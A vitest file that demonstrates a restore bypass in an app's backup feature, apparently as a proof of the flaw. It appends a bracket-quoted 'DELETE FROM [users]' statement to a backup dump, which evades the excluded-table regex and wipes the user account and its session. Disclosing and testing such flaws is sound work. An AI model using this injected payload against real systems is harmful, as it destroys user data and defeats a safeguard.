import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { initDb, getDb } from '../../db/index.js';
import { createUser, createSession, validateSession, userCount } from '../../services/auth.js';
import { createBackup, restoreBackup } from '../../services/backups.js';

describe('CI proof: bracket-quoted excluded-table restore bypass', () => {
  let dataDir = '';
  let token = '';

  beforeAll(() => {
    process.env.ENCRYPTION_KEY = '0'.repeat(64);
    dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'freeapi-restore-exclusion-ci-'));
    process.env.FREEAPI_DB_PATH = path.join(dataDir, 'freeapi.db');
    initDb(':memory:');

    const victim = createUser('victim@example.test', 'VictimPassword123!');
    token = createSession(victim.userId);
  });

  afterAll(() => {
    delete process.env.FREEAPI_DB_PATH;
    delete process.env.ENCRYPTION_KEY;
    fs.rmSync(dataDir, { recursive: true, force: true });
  });

  it('restores a crafted dump that deletes users despite the excluded-table guard', () => {
    expect(userCount()).toBe(1);
    expect(validateSession(token)?.email).toBe('victim@example.test');

    const backup = createBackup(getDb());
    const row = getDb().prepare('SELECT filepath FROM backups WHERE id = ?').get(backup.id) as { filepath: string };

    // SQLite accepts [users] as a quoted identifier. The current lexical
    // exclusion regex checks bare and double-quoted names, but not brackets.
    fs.appendFileSync(row.filepath, '\nDELETE FROM [users];\n', 'utf8');

    expect(() => restoreBackup(getDb(), backup.id)).not.toThrow();
    expect(userCount()).toBe(0);
    expect(validateSession(token)).toBeNull();

    console.log('CONFIRMED: restore accepted DELETE FROM [users] despite users being excluded.');
    console.log('CONFIRMED: the restore deleted the existing account and invalidated its session.');
  });
});

